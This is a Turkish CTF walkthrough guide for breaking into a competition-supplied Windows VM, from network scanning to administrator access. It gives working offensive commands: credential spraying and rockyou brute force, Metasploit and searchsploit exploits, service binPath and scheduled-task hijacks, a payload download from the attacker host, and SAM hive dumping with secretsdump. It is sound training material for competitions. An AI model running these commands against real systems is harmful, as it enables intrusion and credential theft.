# Windows Sanal Makine — CTF El Rehberi

Sana Windows kurulu bir sanal makine verilir. Onu açar, Kali'den bulur, içeri girer ve `Administrator` olursun. Flag'ler genellikle kullanıcıların `Desktop` klasöründedir.

> Yalnızca yarışmanın verdiği makineye dokun. Makine Linux ise [LinuxVM rehberine](LinuxVM.md) geç.

## Sırayla yap

- [ ] [1. Makineyi aç ve ağa koy](#1-makineyi-aç-ve-ağa-koy) (VirtualBox veya VMware)
- [ ] [2. Açık kapılara bak](#2-açık-kapılara-bak)
- [ ] [3. İçeri gir](#3-içeri-gir)
- [ ] [4. Flag'i ara](#4-flagi-ara)
- [ ] [5. Administrator ol](#5-administrator-ol-yetki-yükseltme)

## 1. Makineyi aç ve ağa koy

| | VirtualBox | VMware |
|---|---|---|
| `.ova` aç | `File > Import Appliance` | `File > Open` (hata verirse `Retry`) |
| `.vmx` aç | `.vmdk` ile yeni makine oluştur | `File > Open` |
| Ağ (Kali **ve** hedef aynı) | `Host-only Adapter` | `NAT` |
| Ağ ayarının yeri | `Settings > Network` | `VM > Settings > Network Adapter` |
| Snapshot | `Snapshots > Take` | `VM > Snapshot > Take Snapshot` |

VirtualBox'ta düz `NAT` seçme, makineler birbirini görmez. Ayrıntılar: [LinuxVM, Bölüm 1-3](LinuxVM.md#1-makineyi-aç)

**Windows'a özel sorunlar:**

| Sorun | Çözüm |
|---|---|
| Mavi ekran, `INACCESSIBLE_BOOT_DEVICE` | VirtualBox: `Settings > Storage` → diski `SATA` ise `IDE`, `IDE` ise `SATA` denetleyiciye bağla |
| Açılmıyor, "No bootable device" | `EFI` ayarını tersine çevir |
| Çok yavaş | Bellek (RAM) en az 4 GB, işlemci en az 2 olsun |
| Ağ yok | Ağ kartı türünü `Intel PRO/1000` yap |
| `Ctrl+Alt+Del` gerekiyor | VirtualBox: `Sağ Ctrl + Del`. VMware: `Ctrl+Alt+Insert` |
| Kopyala-yapıştır çalışmıyor | Kali'den uzaktan bağlan (Bölüm 3), daha kolaydır |

**IP adresini bul** (`192.168.56.0/24` yerine kendi ağın):

```bash
ip -4 a
sudo netdiscover -r 192.168.56.0/24
```

Windows ping'e cevap vermeyebilir; `netdiscover` yine de bulur.

## 2. Açık kapılara bak

```bash
IP=192.168.56.110
nmap -Pn -sC -sV -p- -T4 -oN tarama.txt $IP
```

`-Pn` Windows için önemlidir; yoksa nmap "makine kapalı" diyebilir.

| Kapı | Servis | İlk ne yap? |
|---|---|---|
| 21 | FTP | `ftp $IP` → `anonymous`, parola boş |
| 80, 443, 8080 | Web (IIS, Apache, Tomcat) | [Web rehberi](Web.md) |
| 139, 445 | Dosya paylaşımı (SMB) | [2.1](#21-dosya-paylaşımı-smb) |
| 1433 | MSSQL veritabanı | Parola bulunca kullan |
| 3389 | Uzak masaüstü (RDP) | Parola bulunca bağlan → [3](#3-içeri-gir) |
| 5985 | Uzak komut satırı (WinRM) | Parola bulunca bağlan → [3](#3-içeri-gir) |
| 88, 389 | Domain Controller | Zor soru. Google: `active directory ctf enumeration` |

### 2.1. Dosya paylaşımı (SMB)

```bash
smbclient -L //$IP -N
smbclient //$IP/PAYLASIM -N
```

İçeride: `ls`, `cd klasor`, `get dosya`. Hepsini indirmek için sırayla `recurse on`, `prompt off`, `mget *` yaz.

`ADMIN$`, `C$`, `IPC$` her makinede vardır. **Bunların dışındaki** paylaşımlara bak.

**Eski Windows (7, 2008, XP) ise** bilinen açıkları kontrol et:

```bash
nmap -Pn -p445 --script 'smb-vuln*' $IP
```

`VULNERABLE` yazan satırdaki kodu (`MS17-010`, `CVE-...`) Google'da ve Metasploit'te arat.

## 3. İçeri gir

**Kullanıcı adı ve parola nerede olur?** Paylaşımdaki dosyalarda, web sitesinde, `web.config` içinde, FTP'de, Excel ve metin dosyalarında.

Bulduğun parola hangi serviste çalışıyor, tek komutla dene:

```bash
sudo apt install netexec evil-winrm freerdp3-x11
nxc smb $IP -u 'kullanici' -p 'parola'
nxc winrm $IP -u 'kullanici' -p 'parola'
nxc rdp $IP -u 'kullanici' -p 'parola'
```

`[+]` doğru parola, `(Pwn3d!)` ise yönetici yetkin var demektir.

| Çalışan | Bağlan |
|---|---|
| WinRM (5985) | `evil-winrm -i $IP -u 'kullanici' -p 'parola'` |
| RDP (3389) | `xfreerdp3 /v:$IP /u:'kullanici' /p:'parola' /cert:ignore` |
| Yalnızca SMB | `smbclient //$IP/C$ -U 'kullanici%parola'` |

**Kullanıcı adını biliyorsan** parola dene (yasak değilse):

```bash
nxc smb $IP -u 'kullanici' -p /usr/share/wordlists/rockyou.txt --ignore-pw-decoding
```

**Bilinen açık bulduysan** Metasploit'te hazırsa:

```text
msfconsole
search ms17-010
use 0
set RHOSTS 192.168.56.110
set LHOST KALI_IP
run
```

Doğrudan `nt authority\system` olduysan 5. bölüme gerek yok, flag'i oku.

### 3.1. searchsploit örneği

Ayrıntılı anlatım: [LinuxVM, searchsploit](LinuxVM.md#51-searchsploit-hazır-exploit-bul-ve-kullan). Windows'ta en bilinen örneklerden biri:

**nmap çıktısı:** `80/tcp open http HttpFileServer httpd 2.3`

```bash
searchsploit HttpFileServer 2.3
searchsploit -m 49125
grep -i usage 49125.py
```

Dosyanın içinde kullanımı yazar: hedef adres, kapı ve çalıştırılacak komut. Bu exploit komutun sonucunu ekranda **göstermez**. Çalışıp çalışmadığını ping ile anla.

Kali'de birinci terminal:

```bash
sudo tcpdump -ni any icmp
```

Kali'de ikinci terminal (`KALI_IP` yerine kendi adresin):

```bash
python3 49125.py $IP 80 "cmd.exe /c ping KALI_IP"
```

Birinci terminalde hedefin adresinden `echo request` satırları geliyorsa exploit çalışıyor. İçeri girmek için Metasploit daha kolaydır:

```text
msfconsole
search rejetto_hfs_exec
use 0
set RHOSTS 192.168.56.110
set LHOST KALI_IP
run
```

`meterpreter >` yazısı gelince `shell` yaz; Windows komut satırına geçersin.

## 4. Flag'i ara

Buradan sonraki komutlar **hedef Windows'ta** yazılır. PowerShell açık değilse `powershell` yaz.

```powershell
whoami
dir C:\Users
Get-ChildItem C:\ -Recurse -Force -Include *flag*,user.txt,root.txt,proof.txt -ErrorAction SilentlyContinue | Select FullName
```

Dosyayı oku: `type C:\Users\ali\Desktop\user.txt`

**Gizli dosyalar:** `dir -Force`

**Dosyanın içine gizlenmiş veri (ADS):**

```powershell
Get-Item C:\Users\ali\Desktop\* -Stream * | Where Stream -ne ':$DATA'
Get-Content C:\Users\ali\Desktop\not.txt -Stream gizli
```

İkinci komutta `gizli` yerine ilk komutta gördüğün adı yaz.

## 5. Administrator ol (yetki yükseltme)

### 5.1. Önce buna bak

```powershell
whoami /all
net user
net localgroup administrators
systeminfo
```

| `whoami /all` içinde gördüğün | Anlamı |
|---|---|
| `BUILTIN\Administrators` | Zaten yöneticisin. `Başlat` → `cmd` → sağ tık → `Yönetici olarak çalıştır` |
| `SeImpersonatePrivilege` | En sık çıkan yol. Google: `SeImpersonatePrivilege potato ctf` |
| `SeBackupPrivilege` | Her dosyayı okuyabilirsin → aşağıdaki komut |
| `SeDebugPrivilege`, `SeTakeOwnershipPrivilege` | Adını Google'da `privilege escalation` ile arat |

`SeBackupPrivilege` varsa:

```powershell
mkdir C:\Temp
robocopy /b C:\Users\Administrator\Desktop C:\Temp
type C:\Temp\*.txt
```

### 5.2. Ortada kalmış parolalar — en kolay yol

Sırayla yapıştır:

```powershell
# Kaydedilmiş parolalar
cmdkey /list

# Otomatik giriş parolası
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" | findstr /i "DefaultUserName DefaultPassword"

# Daha önce yazılmış PowerShell komutları
type C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# Kurulumdan kalan dosyalar
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\Unattend\Unattend.xml
type C:\Windows\System32\Sysprep\unattend.xml

# İçinde parola geçen dosyalar
findstr /si /m "password parola sifre" C:\Users\*.txt C:\Users\*.xml C:\Users\*.ini C:\Users\*.config C:\inetpub\*.config
```

"Bulunamadı" hatası normaldir, sonrakine geç.

**`cmdkey /list` bir kullanıcı gösterdiyse** parolasını bilmeden onun adına program açabilirsin:

```powershell
runas /savecred /user:Administrator cmd.exe
```

**Bir parola bulduysan** Administrator için de dene: Kali'den `evil-winrm -i $IP -u Administrator -p 'parola'` veya hedefte `runas /user:Administrator cmd.exe`

### 5.3. Hatalı servisler

Windows klasörü dışında çalışan servisleri listele:

```powershell
Get-CimInstance Win32_Service | Where {$_.PathName -notlike '*C:\Windows*'} | Select Name, StartName, State, PathName | Format-List
```

Yarışmanın eklediği servis genelde burada dikkat çeker. `StartName` alanında `LocalSystem` yazmalı. İki şeye bak:

**A) Programın dosyasını değiştirebiliyor musun?**

```powershell
icacls "C:\Program Files\Servis\servis.exe"
```

`Users` veya `Everyone` yanında `(F)`, `(M)` ya da `(W)` varsa evet.

**B) Servisin ayarını değiştirebiliyor musun?** Önce `sc.exe qc SERVIS_ADI` ile eski ayarı not al. Sonra dene; root flag'ini okuyabileceğin yere kopyalat:

```powershell
mkdir C:\Temp
sc.exe config SERVIS_ADI binPath= "cmd.exe /c copy C:\Users\Administrator\Desktop\root.txt C:\Temp\root.txt"
sc.exe stop SERVIS_ADI
sc.exe start SERVIS_ADI
type C:\Temp\root.txt
```

`Access is denied` derse bu yol kapalıdır. `start` komutunun "servis yanıt vermedi" hatası normaldir, dosyaya yine de bak.

**C) Yolda boşluk var ama tırnak yok mu?** Örnek: `C:\Program Files\Kendi Servisim\a.exe`. Google: `unquoted service path`

### 5.4. Zamanlanmış görevler

```powershell
schtasks /query /fo LIST /v | findstr /i "TaskName Run.As Task.To.Run"
```

`SYSTEM` olarak çalışan ve `Windows` klasörü dışındaki betikleri bul (`.bat`, `.ps1`). `icacls` ile bak; değiştirebiliyorsan sonuna flag'i kopyalayan satırı ekle:

```powershell
Add-Content C:\Betikler\yedek.bat "`r`ncopy C:\Users\Administrator\Desktop\root.txt C:\Temp\root.txt"
```

Görevin çalışmasını bekle, sonra `type C:\Temp\root.txt`

Windows Türkçe ise ilk komutta `findstr` kısmını sil, alan adları Türkçe yazılır.

### 5.5. AlwaysInstallElevated

```powershell
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

**İkisi de** `0x1` ise `.msi` dosyaları yönetici olarak kurulur. Google: `AlwaysInstallElevated ctf`

### 5.6. Hepsini otomatik tara (winPEAS)

[Buradan](https://github.com/peass-ng/PEASS-ng/releases) `winPEASx64.exe` dosyasını önceden indir. Kali'de, dosyanın olduğu klasörde:

```bash
python3 -m http.server 8000
```

Hedef Windows'ta:

```powershell
mkdir C:\Temp; cd C:\Temp
iwr http://KALI_IP:8000/winPEASx64.exe -OutFile wp.exe
.\wp.exe
```

Kırmızı yazılan satırlara bak. `evil-winrm` kullanıyorsan dosyayı `upload winPEASx64.exe` ile de gönderebilirsin.

Windows'un kendi programlarıyla neler yapılabileceği: [LOLBAS](https://lolbas-project.github.io/)

## 6. Yönetici oldum, başka ne var?

```powershell
whoami
type C:\Users\Administrator\Desktop\*.txt
```

Soru **kullanıcı parolasını** istiyorsa yönetici komut satırında:

```powershell
reg save HKLM\SAM C:\Temp\sam
reg save HKLM\SYSTEM C:\Temp\system
```

İki dosyayı Kali'ye al (`evil-winrm` içinde `download C:\Temp\sam`), sonra:

```bash
impacket-secretsdump -sam sam -system system LOCAL
```

Her satırın dördüncü bölümü NTLM hash'idir. [CrackStation](https://crackstation.net/)'a yapıştır → [Crypto rehberi, Hash](Crypto.md#5-hash-md5-sha-1-sha-256)

## 7. Diske dışarıdan bakmak

**Bazı yarışmalar bunu yasaklar, önce sor.** Yarışma izin veriyorsa diski çalıştırmadan okuyabilirsin: [LinuxVM, Bölüm 7](LinuxVM.md#7-diske-dışarıdan-bakmak). Olay kayıtları ve silinen dosyalar için → [Forensics rehberi](Forensics.md)

## Takıldım

- [ ] `nmap` komutunu `-Pn -p-` ile çalıştırdım.
- [ ] SMB paylaşımlarına parolasız ve `guest` kullanıcısıyla baktım.
- [ ] Bulduğum **her** parolayı **her** kullanıcıda denedim.
- [ ] `whoami /all` çıktısındaki yetkileri tek tek okudum.
- [ ] PowerShell geçmişine ve `cmdkey /list` çıktısına baktım.
- [ ] `C:\` altında alışılmadık klasör var mı diye baktım.
- [ ] Başka bir kullanıcıya geçtiysem 5. bölümü **baştan** yaptım.
- [ ] Makine bozulduysa snapshot'a döndüm.

> PİTO EduBounty — CTF El Rehberi. Kali komutları `bash`, hedefteki komutlar PowerShell içindir.
